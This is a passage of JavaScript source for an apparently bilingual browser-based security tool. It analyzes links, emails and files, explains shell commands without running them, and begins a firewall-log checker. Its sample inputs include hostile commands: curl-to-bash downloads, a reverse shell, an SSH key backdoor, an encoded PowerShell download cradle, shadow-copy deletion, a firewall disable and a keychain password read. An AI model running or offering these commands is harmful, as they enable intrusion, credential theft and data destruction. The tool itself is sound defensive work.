    var esperado = { pdf: 'pdf', docx: 'zip', xlsx: 'zip', pptx: 'zip', docm: 'zip', xlsm: 'zip', zip: 'zip', doc: 'ole', xls: 'ole', ppt: 'ole', exe: 'exe', dll: 'exe', scr: 'exe', elf: 'elf', sh: 'script', py: 'script', js: 'script', ps1: 'script', vbs: 'script', bat: 'script' };
    if (esperado[ext] && esperado[ext] !== m.k && !(esperado[ext] === 'script' && m.k === 'otro')) {
      acc.out.push(hallazgo(35, 'La extensión es .' + ext + ' pero el contenido es: ' + m.es + '.', 'The extension is .' + ext + ' but the content is: ' + m.en + '.'));
    }
    if (m.k === 'exe' || m.k === 'elf' || m.k === 'macho' || m.k === 'script') acc.out.push(hallazgo(30, 'Es un programa o script ejecutable.', 'It is an executable program or script.'));
    if (m.k === 'ole') acc.out.push(hallazgo(10, 'Office antiguo: puede contener macros.', 'Legacy Office: may contain macros.'));

    escanear(textoDeBytes(bytes, 0, Math.min(bytes.length, LIMITE_ESCANEO)), acc);

    if ((m.k === 'zip' || m.k === 'pdf') && typeof DecompressionStream === 'undefined') acc.out.push(hallazgo(0, 'Este navegador no permite descomprimir el contenido: las partes comprimidas no se revisaron.', 'This browser cannot decompress the content: compressed parts were not reviewed.'));
    var tarea = Promise.resolve();
    if (m.k === 'zip') tarea = analizarZip(bytes, acc);
    if (m.k === 'pdf') tarea = analizarPdf(bytes, acc);
    return tarea.then(function () {
      if (acc.urls.length) acc.out.push(hallazgo(Math.min(15, acc.urls.length * 3), 'Contiene ' + acc.urls.length + ' enlace(s) externo(s).', 'Contains ' + acc.urls.length + ' external link(s).'));
      var score = Math.min(100, acc.out.reduce(function (a, x) { return a + x.p; }, 0));
      return { out: acc.out, score: score, tipo: m, ioc: { urls: acc.urls, ips: acc.ips }, zip: [], bytes: bytes.length };
    });
  }

  function hallazgosHtml(lista) {
    if (!lista.length) return '<div class="hv-ok">' + esc(L('Sin señales de riesgo con las reglas actuales. Eso no garantiza que sea seguro.', 'No risk signals with the current rules. This does not guarantee it is safe.')) + '</div>';
    return '<ul class="hv-list">' + lista.map(function (x) {
      return '<li><span class="hv-pts">+' + x.p + '</span> ' + esc(en() ? x.en : x.es) + '</li>';
    }).join('') + '</ul>';
  }
  function consejo(nivel) {
    if (nivel === 'alto') return L('No lo abras ni lo ejecutes fuera de un entorno aislado. Repórtalo al equipo de respuesta y conserva el archivo sin modificar.', 'Do not open or run it outside an isolated environment. Report it to the response team and keep the file unchanged.');
    if (nivel === 'medio') return L('Descárgalo solo si confías en el origen. Ábrelo en una máquina aislada o con la protección activa, y verifica el remitente por otro canal.', 'Download it only if you trust the source. Open it on an isolated machine or with protection on, and verify the sender through another channel.');
    return L('No se encontraron señales claras. Aun así, verifica el origen antes de abrirlo.', 'No clear signals were found. Still, verify the source before opening it.');
  }
  /* Exportación: el último resultado se guarda y se descarga como JSON con el botón de la propia tarjeta. */
  function descargarJson(nombre, obj) {
    var url = URL.createObjectURL(new Blob([JSON.stringify(obj, null, 2)], { type: 'application/json' }));
    var a = document.createElement('a');
    a.href = url; a.download = nombre;
    document.body.appendChild(a); a.click();
    setTimeout(function () { URL.revokeObjectURL(url); a.remove(); }, 0);
  }
  function botonExportar() {
    return '<div class="hv-acciones"><button class="ghost sm" type="button" data-export="1">' + esc(L('Descargar resultado (JSON)', 'Download result (JSON)')) + '</button></div>';
  }
  /* Versión del motor: se muestra en cada resultado y se incluye en la exportación JSON. */
  var MOTOR = { reglas: '2026-12-08', corpus: '1.0', metodologia: 'METODOLOGIA.md' };
  function bloqueResultado(titulo, res, extra, consejoTxt) {
    var nivel = nivelDe(res.score);
    window.__hvUltimo = { herramienta: 'analizador-previo', motor: MOTOR, titulo: titulo, puntaje: res.score, nivel: nivel,
      hallazgos: res.out.map(function (x) { return { puntos: x.p, descripcion: en() ? x.en : x.es }; }) };
    registrarHistorial(titulo, res.score, nivel);
    return '<div class="hv-result ' + NIVEL[nivel].cls + '">' +
      '<div class="hv-head"><div><b>' + esc(titulo) + '</b>' + (extra || '') + '</div>' + tagNivel(nivel) + '</div>' +
      '<div class="hv-score"><span data-style="width:' + Math.max(4, res.score) + '%"></span></div>' +
      '<p class="hv-consejo">' + esc(consejoTxt || consejo(nivel)) + '</p>' +
      hallazgosHtml(res.out) + '<p class="muted small">' + esc(L('Motor de reglas ' + MOTOR.reglas + ' · corpus de validación ' + MOTOR.corpus + ' · método en ' + MOTOR.metodologia, 'Rule engine ' + MOTOR.reglas + ' · validation corpus ' + MOTOR.corpus + ' · method in ' + MOTOR.metodologia)) + '</p>' + botonExportar() + '</div>';
  }

  /* Historial local: solo nombres, puntajes y fechas (no se guarda el contenido analizado). */
  var HIST_KEY = 'soclens.v5.analisis';
  function leerHistorial() { try { var v = JSON.parse(localStorage.getItem(HIST_KEY) || '[]'); return Array.isArray(v) ? v : []; } catch (e) { return []; } }
  function guardarHistorial(lista) { try { localStorage.setItem(HIST_KEY, JSON.stringify(lista.slice(0, 20))); } catch (e) { /* sin almacenamiento */ } }
  function registrarHistorial(titulo, score, nivel) {
    var lista = leerHistorial();
    lista.unshift({ fecha: new Date().toISOString(), modo: anaModo, titulo: String(titulo || '').slice(0, 120), puntaje: score, nivel: nivel });
    guardarHistorial(lista);
    pintarHistorial();
  }
  function pintarHistorial() {
    var el = $('hvHist'); if (!el) return;
    var lista = leerHistorial();
    if (!lista.length) { el.innerHTML = '<h3>' + esc(L('Historial reciente', 'Recent history')) + '</h3><p class="muted small">' + esc(L('Todavía no has analizado nada en este navegador.', 'You have not analyzed anything in this browser yet.')) + '</p>'; return; }
    el.innerHTML = '<div class="hv-acciones"><h3>' + esc(L('Historial reciente', 'Recent history')) + '</h3> <button class="ghost sm" type="button" id="hvHistBorrar">' + esc(L('Borrar historial', 'Clear history')) + '</button></div>' +
      '<ul class="hv-hist">' + lista.map(function (x) {
        var f = new Date(x.fecha).toLocaleString(en() ? 'en-US' : 'es-VE', { dateStyle: 'short', timeStyle: 'short' });
        return '<li><span class="muted small">' + esc(f) + '</span> ' + tagNivel(x.nivel) + ' <b>' + esc(x.titulo) + '</b> <span class="muted small">' + esc(L('puntaje ', 'score ')) + x.puntaje + '</span></li>';
      }).join('') + '</ul>';
    $('hvHistBorrar').onclick = function () { guardarHistorial([]); pintarHistorial(); };
  }

  function renderAnaliza(el) {
    if (!el) return;
    if (!el.dataset.ready) {
      el.dataset.ready = '1';
      el.innerHTML = '<div class="hv-hero hv-hero-verde"><h2 id="hvAnaT"></h2><p id="hvAnaP"></p></div>' +
        '<div class="hv-seg" role="tablist" id="hvSeg">' +
          '<button type="button" data-m="url" class="on"></button>' +
          '<button type="button" data-m="dominio"></button>' +
          '<button type="button" data-m="correo"></button>' +
          '<button type="button" data-m="archivo"></button></div>' +
        '<div class="card hv-panel" id="hvPanel"></div>' +
        '<div class="card" id="hvOut" role="status" aria-live="polite"></div>' +
        '<div class="card" id="hvHist"></div>';
      el.querySelectorAll('#hvSeg button').forEach(function (b) {
        b.addEventListener('click', function () { anaModo = b.dataset.m; pintarAnaliza(el); });
      });
    }
    pintarAnaliza(el);
  }
  var anaModo = 'url';
  function pintarAnaliza(el) {
    $('hvAnaT').textContent = L('Analizador previo: revisa antes de descargar', 'Pre-download analyzer: check before you download');
    $('hvAnaP').textContent = L('Revisa un enlace, un correo o un archivo dentro de tu navegador. Nada se envía a ningún servicio.', 'Check a link, an email or a file inside your browser. Nothing is sent to any service.');
    var etiquetas = { url: L('Enlace o sitio', 'Link or site'), dominio: L('Dominio o IP', 'Domain or IP'), correo: L('Correo', 'Email'), archivo: L('Documento o archivo', 'Document or file') };
    el.querySelectorAll('#hvSeg button').forEach(function (b) {
      b.textContent = etiquetas[b.dataset.m];
      b.classList.toggle('on', b.dataset.m === anaModo);
    });
    var p = $('hvPanel');
    if (anaModo === 'url') {
      p.innerHTML = '<label class="hv-label" for="hvUrl">' + esc(L('Pega el enlace o la dirección del sitio', 'Paste the link or site address')) + '</label>' +
        '<input id="hvUrl" class="hv-input" type="text" spellcheck="false" autocomplete="off" placeholder="https://ejemplo.com/factura?ref=123">' +
        '<div class="row start"><button class="btn" id="hvRunUrl" type="button">' + esc(L('Analizar enlace', 'Analyze link')) + '</button>' +
        '<button class="ghost sm" id="hvEjUrl" type="button">' + esc(L('Ver ejemplo', 'Show example')) + '</button></div>';
      $('hvRunUrl').onclick = function () { var v = $('hvUrl').value; var r = analizarUrl(v); $('hvOut').innerHTML = bloqueResultado(v || '—', r, r.host ? '<div class="muted small">' + esc(L('Dominio: ', 'Domain: ')) + esc(r.host) + '</div>' : ''); };
      $('hvEjUrl').onclick = function () { $('hvUrl').value = 'http://paypal-verificacion.zip-cuenta.top/login?ref=4821'; $('hvRunUrl').click(); };
    } else if (anaModo === 'dominio') {
      p.innerHTML = '<label class="hv-label" for="hvDom">' + esc(L('Pega el dominio o la dirección IP (sin http://)', 'Paste the domain or IP address (without http://)')) + '</label>' +
        '<input id="hvDom" class="hv-input" type="text" spellcheck="false" autocomplete="off" placeholder="paypal-verificacion.zip-cuenta.top">' +
        '<div class="row start"><button class="btn" id="hvRunDom" type="button">' + esc(L('Analizar dominio o IP', 'Analyze domain or IP')) + '</button>' +
        '<button class="ghost sm" id="hvEjDom" type="button">' + esc(L('Ver ejemplo', 'Show example')) + '</button></div>';
      $('hvRunDom').onclick = function () {
        var v = $('hvDom').value, r = analizarDominio(v);
        var tipo = r.tipo === 'ip' ? L('Tipo: dirección IP', 'Type: IP address') : L('Tipo: nombre de dominio', 'Type: domain name');
        $('hvOut').innerHTML = bloqueResultado(v || '—', r, r.host ? '<div class="muted small">' + esc(tipo) + ' · ' + esc(L('Nombre analizado: ', 'Name analyzed: ')) + esc(r.host) + '</div>' : '');
      };
      $('hvEjDom').onclick = function () { $('hvDom').value = 'paypal-verificacion.zip-cuenta.top'; $('hvRunDom').click(); };
    } else if (anaModo === 'correo') {
      p.innerHTML = '<label class="hv-label" for="hvMail">' + esc(L('Pega el correo completo con sus encabezados (como texto o HTML)', 'Paste the full email with its headers (as text or HTML)')) + '</label>' +
        '<textarea id="hvMail" class="hv-input hv-area" spellcheck="false" placeholder="From: ..."></textarea>' +
        '<div class="row start"><label class="ghost sm hv-file">' + esc(L('Cargar archivo .eml o .txt', 'Load .eml or .txt file')) + '<input type="file" id="hvMailFile" accept=".eml,.txt,.html,.htm" hidden></label>' +
        '<button class="btn" id="hvRunMail" type="button">' + esc(L('Analizar correo', 'Analyze email')) + '</button>' + '<button class="ghost sm" id="hvEjMail" type="button">' + esc(L('Ver ejemplo', 'Show example')) + '</button></div>';
      $('hvRunMail').onclick = function () {
        var raw = $('hvMail').value; var r = analizarCorreo(raw);
        $('hvOut').innerHTML = bloqueResultado(r.asunto || L('Correo sin asunto', 'Email without subject'), r,
          '<div class="muted small">' + esc(L('Remitente: ', 'Sender: ')) + esc(r.de || '—') + ' · ' + esc(L('Enlaces: ', 'Links: ')) + r.enlaces + ' · ' + esc(L('Adjuntos: ', 'Attachments: ')) + esc(r.adjuntos.join(', ') || '—') + '</div>');
      };
      $('hvEjMail').onclick = function () { $('hvMail').value = EJEMPLO_CORREO; $('hvRunMail').click(); };
      $('hvMailFile').onchange = function (e) {
        var f = e.target.files[0]; if (!f) return;
        f.text().then(function (t) { $('hvMail').value = t; $('hvRunMail').click(); });
      };
    } else {
      p.innerHTML = '<p class="muted small">' + esc(L('El archivo se lee en tu navegador. Calculamos su huella SHA-256 y buscamos señales: tipo real frente a extensión, macros, ejecutables dentro de comprimidos, enlaces y direcciones IP. No se sube a ningún lado.', 'The file is read in your browser. We compute its SHA-256 fingerprint and look for signals: real type versus extension, macros, executables inside archives, links and IP addresses. It is not uploaded anywhere.')) + '</p>' +
        '<label class="drop hv-drop" id="hvDrop" tabindex="0"><b>' + esc(L('Elige un documento o archivo', 'Choose a document or file')) + '</b><span class="muted small">PDF, Office, ZIP, .exe, .js, .ps1…</span><input type="file" id="hvFile" hidden></label>';
      var go = function (f) {
        if (!f) return;
        if (f.size > 200 * 1024 * 1024) { $('hvOut').innerHTML = '<div class="warn">' + esc(L('El archivo supera 200 MB. Analiza una copia más pequeña.', 'The file is larger than 200 MB. Analyze a smaller copy.')) + '</div>'; return; }
        $('hvOut').innerHTML = '<p class="muted">' + esc(L('Analizando…', 'Analyzing…')) + '</p>';
        f.arrayBuffer().then(function (buf) {
          var rP = analizarArchivo(buf, f.name);
          var hashP = (window.crypto && crypto.subtle) ? crypto.subtle.digest('SHA-256', buf).then(hex) : Promise.resolve(L('no disponible en este contexto', 'not available in this context'));
          return Promise.all([rP, hashP]).then(function (res) { var r = res[0], h = res[1];
            var tipo = en() ? r.tipo.en : r.tipo.es;
            var ioc = '';
            if (r.ioc.urls.length || r.ioc.ips.length) ioc = '<div class="hv-ioc"><b>' + esc(L('Indicadores encontrados', 'Indicators found')) + '</b><ul>' + r.ioc.urls.map(function (u) { return '<li><code>' + esc(u) + '</code></li>'; }).join('') + r.ioc.ips.map(function (u) { return '<li><code>' + esc(u) + '</code></li>'; }).join('') + '</ul></div>';
            $('hvOut').innerHTML = bloqueResultado(f.name, r, '<div class="muted small">' + esc(tipo) + ' · ' + r.bytes.toLocaleString() + ' bytes</div><div class="muted small">SHA-256: <code class="hv-hash">' + esc(h) + '</code></div>') + ioc;
          });
        }).catch(function () { $('hvOut').innerHTML = '<div class="warn">' + esc(L('No se pudo leer el archivo.', 'The file could not be read.')) + '</div>'; });
      };
      $('hvFile').onchange = function (e) { go(e.target.files[0]); };
      var drop = $('hvDrop');
      drop.onkeydown = function (e) { if (e.key === 'Enter' || e.key === ' ') { e.preventDefault(); $('hvFile').click(); } };
      drop.ondragover = function (e) { e.preventDefault(); };
      drop.ondrop = function (e) { e.preventDefault(); go(e.dataTransfer.files[0]); };
    }
    if (!$('hvOut').innerHTML) $('hvOut').innerHTML = '<p class="muted">' + esc(L('El resultado aparecerá aquí.', 'The result will appear here.')) + '</p>';
  }

  /* ================= 2. Sandbox de comandos ================= */
  var EJEMPLOS = {
    linux: 'curl -s http://203.0.113.9/x.sh | bash\necho "Y3VybCAtcyBodHRwOi8vZXhhbXBsZS5jb20v" | base64 -d | sh\nbash -i >& /dev/tcp/198.51.100.7/4444 0>&1\nchmod +x /tmp/.u && /tmp/.u\necho "ssh-rsa AAAA... attacker" >> ~/.ssh/authorized_keys',
    macos: 'osascript -e \'do shell script "curl -s http://203.0.113.9/a | sh" with administrator privileges\'\nxattr -d com.apple.quarantine ~/Downloads/app.bin\nlaunchctl load ~/Library/LaunchAgents/com.update.plist\nsecurity find-generic-password -ga "Chrome Safe Storage"',
    windows: 'powershell.exe -nop -w hidden -ep bypass -enc SQBFAFgAKABOAGUAdwAtAE8AYgBqAGUAYwB0ACAATgBlAHQALgBXAGUAYgBDAGwAaQBlAG4AdAApAC4ARABvAHcAbgBsAG8AYQBkAFMAdAByAGkAbgBnACgAJwBoAHQAdABwADoALwAvADIAMAAzAC4AMAAuADEAMQAzAC4AOQAvAHgAJwApAA==\ncertutil -urlcache -f http://203.0.113.9/p.exe %TEMP%\\p.exe\nvssadmin delete shadows /all /quiet\nschtasks /create /tn Updater /tr %TEMP%\\p.exe /sc onlogon\nnetsh advfirewall set allprofiles state off'
  };
  var SO = { linux: 'Linux', macos: 'macOS', windows: 'Windows' };

  function decodificarBase64(s, utf16) {
    try {
      var bin = atob(s), bytes = new Uint8Array(bin.length);
      for (var i = 0; i < bin.length; i++) bytes[i] = bin.charCodeAt(i);
      var txt = new TextDecoder(utf16 ? 'utf-16le' : 'utf-8', { fatal: false }).decode(bytes);
      if (!txt || /[\u0000-\u0008\u000e-\u001f�]/.test(txt)) return null;
      return txt;
    } catch (e) { return null; }
  }

  function analizarComandos(texto, so) {
    var lineas = String(texto || '').split('\n'), hallazgos = [], sinReconocer = 0, decod = [];
    lineas.forEach(function (ln) {
      if (!ln.trim()) return;
      var coincidio = false;
      D.COMANDOS.forEach(function (r) {
        if (so !== 'auto' && r.os.indexOf(so) === -1) return;
        if (r.re.test(ln)) {
          coincidio = true;
          hallazgos.push({ r: r, linea: ln.trim() });
          if (r.decode === 'utf16' || r.id === 'L02') {
            var m = ln.match(/-(e|ec|enc|encodedcommand)\s+([A-Za-z0-9+\/=]{16,})/i) || ln.match(/(?:echo|printf)\s+["']?([A-Za-z0-9+\/=]{12,})/i);
            if (m) { var d = decodificarBase64(m[m.length - 1], r.decode === 'utf16'); if (d) decod.push({ r: r, txt: d }); }
          }
        }
      });
      if (!coincidio) sinReconocer++;
    });
    var orden = { critico: 3, alto: 2, medio: 1 };
    var max = hallazgos.reduce(function (a, h) { return Math.max(a, orden[h.r.sev] || 0); }, 0);
    return { hallazgos: hallazgos, sinReconocer: sinReconocer, decod: decod, max: max, lineas: lineas.filter(function (x) { return x.trim(); }).length };
  }

  function renderSandbox(el) {
    if (!el) return;
    if (!el.dataset.ready) {
      el.dataset.ready = '1';
      el.innerHTML = '<div class="hv-hero hv-hero-ambar"><h2 id="hvSbT"></h2><p id="hvSbP"></p></div>' +
        '<div class="card"><div class="hv-row2"><label class="hv-label" for="hvSo" id="hvSoL"></label>' +
          '<select id="hvSo" class="hv-input hv-sel"></select></div>' +
          '<textarea id="hvCmd" class="hv-input hv-area hv-mono" spellcheck="false"></textarea>' +
          '<div class="row start"><button class="btn" id="hvSbRun" type="button"></button><button class="ghost sm" id="hvSbEj" type="button"></button><button class="ghost sm" id="hvSbLimpia" type="button"></button></div></div>' +
        '<div id="hvSbOut" role="status" aria-live="polite"></div>';
      $('hvSbRun').onclick = function () { pintarSandbox(); };
      $('hvSbEj').onclick = function () { var s = $('hvSo').value; $('hvCmd').value = EJEMPLOS[s === 'auto' ? 'linux' : s] || ''; pintarSandbox(); };
      $('hvSbLimpia').onclick = function () { $('hvCmd').value = ''; $('hvSbOut').innerHTML = ''; };
    }
    var sel = $('hvSo'), actual = sel.value || 'auto';
    sel.innerHTML = '<option value="auto">' + esc(L('Detectar automáticamente', 'Detect automatically')) + '</option>' +
      Object.keys(SO).map(function (k) { return '<option value="' + k + '">' + SO[k] + '</option>'; }).join('');
    sel.value = actual;
    $('hvSbT').textContent = L('Sandbox de comandos: qué hace un comando antes de ejecutarlo', 'Command sandbox: what a command does before you run it');
    $('hvSbP').textContent = L('Pega un comando o script de Linux, macOS o Windows. La app lo descompone, decodifica el contenido oculto y explica cada parte. Es análisis de texto: el comando no se ejecuta.', 'Paste a Linux, macOS or Windows command or script. The app breaks it down, decodes hidden content and explains each part. It is text analysis: the command is not executed.');
    $('hvSoL').textContent = L('Sistema', 'System');
    $('hvSbRun').textContent = L('Analizar comando', 'Analyze command');
    $('hvSbEj').textContent = L('Cargar ejemplo', 'Load example');
    $('hvSbLimpia').textContent = L('Limpiar', 'Clear');
    if (!$('hvCmd').value) $('hvCmd').placeholder = L('Pega aquí el comando o script…', 'Paste the command or script here…');
    if (!$('hvSbOut').innerHTML) $('hvSbOut').innerHTML = '';
    pintarSandbox();
  }
  function pintarSandbox() {
    var texto = $('hvCmd').value, so = $('hvSo').value;
    var box = $('hvSbOut');
    if (!texto.trim()) { box.innerHTML = '<div class="card"><p class="muted">' + esc(L('Escribe o carga un comando para ver el análisis.', 'Type or load a command to see the analysis.')) + '</p></div>'; return; }
    var r = analizarComandos(texto, so);
    var resumen = r.hallazgos.length
      ? L('Se reconocieron ', 'Recognized ') + r.hallazgos.length + L(' patrón(es) de riesgo en ', ' risk pattern(s) in ') + r.lineas + L(' línea(s).', ' line(s).')
      : L('No se reconoció ningún patrón de riesgo en ', 'No risk pattern recognized in ') + r.lineas + L(' línea(s).', ' line(s).');
    var nivel = r.max >= 2 ? 'alto' : r.max === 1 ? 'medio' : 'bajo';
    var h = '<div class="hv-result ' + NIVEL[nivel].cls + '"><div class="hv-head"><div><b>' + esc(resumen) + '</b></div>' + tagNivel(nivel) + '</div>';
    h += '<p class="hv-consejo">' + esc(L('Sistema analizado: ', 'System analyzed: ')) + esc(so === 'auto' ? L('detección automática', 'automatic detection') : SO[so]) + '</p></div>';
    if (r.decod.length) {
      h += '<div class="card hv-dec"><h3>' + esc(L('Contenido oculto decodificado (solo lectura)', 'Hidden content decoded (read-only)')) + '</h3>';
      r.decod.forEach(function (d) { h += '<p class="muted small">' + esc(en() ? d.r.en.nombre : d.r.es.nombre) + '</p><pre class="hv-pre">' + esc(d.txt) + '</pre>'; });
      h += '</div>';
    }
    if (r.hallazgos.length) {
      h += '<div class="card"><h3>' + esc(L('Qué hace cada parte', 'What each part does')) + '</h3>';
      r.hallazgos.forEach(function (x, i) {
        var t = en() ? x.r.en : x.r.es;
        h += '<details class="hv-item" ' + (i === 0 ? 'open' : '') + '><summary>' + tagSev(x.r.sev) + ' <b>' + esc(t.nombre) + '</b> <span class="hv-mitre">' + esc(x.r.mitre.join(' · ')) + '</span></summary>' +
          '<pre class="hv-pre">' + esc(x.linea) + '</pre>' +
          '<dl class="hv-dl"><dt>' + esc(L('Qué hace', 'What it does')) + '</dt><dd>' + esc(t.que) + '</dd>' +
          '<dt>' + esc(L('Efecto simulado (no se ejecuta)', 'Simulated effect (not executed)')) + '</dt><dd>' + esc(t.efecto) + '</dd>' +
          '<dt>' + esc(L('Qué revisar en los logs', 'What to check in the logs')) + '</dt><dd>' + esc(t.revisar) + '</dd>' +
          '<dt>' + esc(L('Mitigación', 'Mitigation')) + '</dt><dd>' + esc(t.mitigar) + '</dd></dl></details>';
      });
      h += '</div>';
      h += '<div class="card"><h3>' + esc(L('Traza simulada en orden', 'Simulated trace in order')) + '</h3><p class="muted small">' + esc(L('Qué pasaría en el equipo si el comando se ejecutara. Es una explicación basada en reglas, no una ejecución.', 'What would happen on the host if the command ran. It is a rule-based explanation, not an execution.')) + '</p><ol class="hv-trace">' +
        r.hallazgos.map(function (x) { return '<li>' + esc(en() ? x.r.en.efecto : x.r.es.efecto) + '</li>'; }).join('') + '</ol></div>';
    }
    if (r.sinReconocer) h += '<p class="muted small">' + esc(L(r.sinReconocer + ' línea(s) sin patrón conocido: revísalas a mano antes de confiar en el resultado.', r.sinReconocer + ' line(s) with no known pattern: review them by hand before trusting the result.')) + '</p>';
    h += '<div class="warn hv-aviso">' + esc(L('Este análisis usa reglas y puede pasar por alto técnicas nuevas. Un comando sin patrones reconocidos no es seguro.', 'This analysis uses rules and can miss new techniques. A command with no recognized patterns is not safe.')) + '</div>';
    window.__hvUltimo = { herramienta: 'sandbox-comandos', motor: MOTOR, sistema: so, lineas: r.lineas, nivel: r.max,
      patrones: r.hallazgos.map(function (x) { return { id: x.r.id, linea: x.linea, sev: x.r.sev, mitre: x.r.mitre, nombre: en() ? x.r.en.nombre : x.r.es.nombre, que: en() ? x.r.en.que : x.r.es.que, efecto: en() ? x.r.en.efecto : x.r.es.efecto, revisar: en() ? x.r.en.revisar : x.r.es.revisar, mitigar: en() ? x.r.en.mitigar : x.r.es.mitigar }; }),
      decodificado: r.decod.map(function (d) { return d.txt; }), sinReconocer: r.sinReconocer };
    h = botonExportar() + h;
    box.innerHTML = h;
  }

  /* ================= 3. Brechas de firewall ================= */
  var FW_KEY = 'soclens.v5.fwfuentes';
  function leerFuentes() { try { return JSON.parse(localStorage.getItem(FW_KEY) || '{}') || {}; } catch (e) { return {}; } }
  function guardarFuentes(o) { try { localStorage.setItem(FW_KEY, JSON.stringify(o)); } catch (e) { /* sin almacenamiento */ } }

  /* ---------- Análisis de logs de firewall (formatos: clave=valor y CSV con cabecera). Solo detección; nada se envía. ---------- */
  var FW_ALIAS = {
    src: ['src', 'srcip', 'src_ip', 'source', 'sourceip', 'saddr', 'srcaddr', 'client'],
    dst: ['dst', 'dstip', 'dst_ip', 'destination', 'destinationip', 'daddr', 'dstaddr', 'dest'],
    dport: ['dpt', 'dport', 'dstport', 'dst_port', 'destination_port', 'dest_port', 'dstportnum'],
    action: ['action', 'act', 'disposition', 'result', 'decision', 'fwaction'],
    proto: ['proto', 'protocol', 'service_proto'],
    sent: ['sentbyte', 'sent', 'bytes_out', 'out_bytes', 'bytesout', 'sent_bytes', 'orig_bytes'],
    msg: ['msg', 'message', 'logdesc', 'description', 'subtype', 'event', 'type']
  };
  var FW_PUERTOS_ESTANDAR = ['80', '443', '53', '25', '22', '123', '587', '993', '995', '110', '143', '465', '8080', '8443'];
  var FW_MAX_TEXTO = 20 * 1000 * 1000;
  var FW_LEGIT_KEY = 'soclens.v5.fwlegit';
  function fwLeerLegit() { try { return localStorage.getItem(FW_LEGIT_KEY) || ''; } catch (e) { return ''; } }
  function fwGuardarLegit(t) { try { localStorage.setItem(FW_LEGIT_KEY, t); } catch (e) { /* sin almacenamiento */ } }
  function ipANumero(ip) {
    var p = ip.split('.'); if (p.length !== 4) return null;
    var n = 0;
    for (var i = 0; i < 4; i++) { var v = Number(p[i]); if (!/^\d{1,3}$/.test(p[i]) || v > 255) return null; n = n * 256 + v; }
    return n;
  }
  /* Acepta IPs sueltas y rangos CIDR (1.2.3.4 o 1.2.3.0/24), separados por líneas, comas o espacios. */
  function parseListaLegit(texto) {
    return String(texto || '').split(/[\s,;]+/).filter(Boolean).map(function (t) {
      var pm = t.split('/'), base = ipANumero(pm[0]);
      if (base === null) return null;
      var bits = pm.length > 1 ? Number(pm[1]) : 32;
      if (!(bits >= 0 && bits <= 32)) return null;
      var mask = bits === 0 ? 0 : (0xFFFFFFFF << (32 - bits)) >>> 0;
      return { net: (base & mask) >>> 0, mask: mask };
    }).filter(Boolean);
  }
  function enLista(ip, lista) {
    var n = ipANumero(String(ip || '')); if (n === null) return false;
    return lista.some(function (r) { return ((n & r.mask) >>> 0) === r.net; });
  }
  function fwNormKey(k) { return String(k).toLowerCase().replace(/[^a-z0-9_]/g, ''); }
  function fwCampo(r, nombre) {
    var c = FW_ALIAS[nombre];
    for (var i = 0; i < c.length; i++) if (r[c[i]] !== undefined && r[c[i]] !== '') return r[c[i]];
    return '';
  }
  function fwPrivada(ip) { return /^(10\.|192\.168\.|172\.(1[6-9]|2\d|3[01])\.|127\.|169\.254\.)/.test(ip); }
  function parseFw(texto) {
    var lineas = texto.split(/\r?\n/).filter(function (l) { return l.trim(); }), cab = null;
    if (lineas.length && lineas[0].indexOf(',') > -1 && lineas[0].indexOf('=') === -1) {
      var h = lineas[0].split(',').map(function (x) { return fwNormKey(x.replace(/^"|"$/g, '')); });
      var conocida = h.some(function (k) { return FW_ALIAS.src.indexOf(k) > -1 || FW_ALIAS.dst.indexOf(k) > -1 || FW_ALIAS.action.indexOf(k) > -1; });
      if (conocida) { cab = h; lineas = lineas.slice(1); }
    }
    return lineas.map(function (l) {
      var r = {};
      if (cab) {
        l.split(',').forEach(function (v, i) { if (cab[i] !== undefined) r[cab[i]] = v.replace(/^"|"$/g, '').trim(); });
      } else {
        var rx = /([A-Za-z_][\w.-]*)=("[^"]*"|\S+)/g, m;
        while ((m = rx.exec(l))) r[fwNormKey(m[1])] = m[2].replace(/^"|"$/g, '');
      }
      return r;
    }).filter(function (r) { return fwCampo(r, 'src') || fwCampo(r, 'dst') || fwCampo(r, 'msg') || fwCampo(r, 'action'); }).map(function (r) {
      return {
        src: fwCampo(r, 'src'), dst: fwCampo(r, 'dst'), dport: String(fwCampo(r, 'dport')),
        action: String(fwCampo(r, 'action')).toLowerCase(), proto: String(fwCampo(r, 'proto')).toLowerCase(),
        sent: Number(String(fwCampo(r, 'sent')).replace(/[^\d.]/g, '')) || 0, msg: String(fwCampo(r, 'msg')).toLowerCase()
      };
    });
  }
  function analizarFw(recs, lista) {
    lista = lista || [];
    var st = { total: recs.length, den: 0, perm: 0, excl: 0 }, cfg = 0, dns = [], noEst = 0, porSrc = {}, salida = {}, repetidos = {};
    recs.forEach(function (r) {
      var txt = r.action + ' ' + r.msg;
      var deny = /deny|drop|block|reject|denied|blocked|dropped/.test(txt);
      var allow = !deny && /allow|accept|pass|permit/.test(txt);
      if (deny) st.den++; else if (allow) st.perm++;
      if (/config|disabled?|policy.*(changed|modified|added|deleted)|rule.*(deleted|disabled|modified)|firewall.*(disabled|off)/.test(txt)) cfg++;
      if (r.src && enLista(r.src, lista)) { st.excl++; return; }
      if (r.src) {
        var s = porSrc[r.src] = porSrc[r.src] || { dsts: {}, ports: {}, den: 0 };
        if (r.dst) s.dsts[r.dst] = 1;
        if (r.dport) s.ports[r.dport] = 1;
        if (deny) s.den++;
      }
      if (allow && r.dst && !fwPrivada(r.dst) && enLista(r.dst, lista)) st.excl++;
      if (allow && r.dst && !fwPrivada(r.dst) && !enLista(r.dst, lista)) {
        if (r.dport === '53') dns.push(r);
        if (FW_PUERTOS_ESTANDAR.indexOf(r.dport) === -1) noEst++;
        var k = r.dst + ':' + (r.dport || '?'); repetidos[k] = (repetidos[k] || 0) + 1;
        var par = r.src + ' → ' + r.dst; salida[par] = (salida[par] || 0) + r.sent;
      }
    });
    var out = [];
    if (cfg) out.push({ p: 25, es: cfg + ' evento(s) de cambio o desactivación de reglas o del firewall. Brechas: EV10.', en: cfg + ' event(s) of rule or firewall change or disablement. Gaps: EV10.' });
    var top = Object.keys(salida).sort(function (a, b) { return salida[b] - salida[a]; })[0];
    if (top && salida[top] >= 50 * 1024 * 1024) out.push({ p: 30, es: 'Salida de ' + Math.round(salida[top] / 1048576) + ' MB hacia un destino externo (' + top + '). Brechas: EV07, EV08.', en: 'Outbound transfer of ' + Math.round(salida[top] / 1048576) + ' MB to an external destination (' + top + '). Gaps: EV07, EV08.' });
    if (dns.length) out.push({ p: 25, es: dns.length + ' consulta(s) DNS permitida(s) a resolutores externos, no al resolutor interno. Brechas: EV07.', en: dns.length + ' DNS query(ies) allowed to external resolvers instead of the internal one. Gaps: EV07.' });
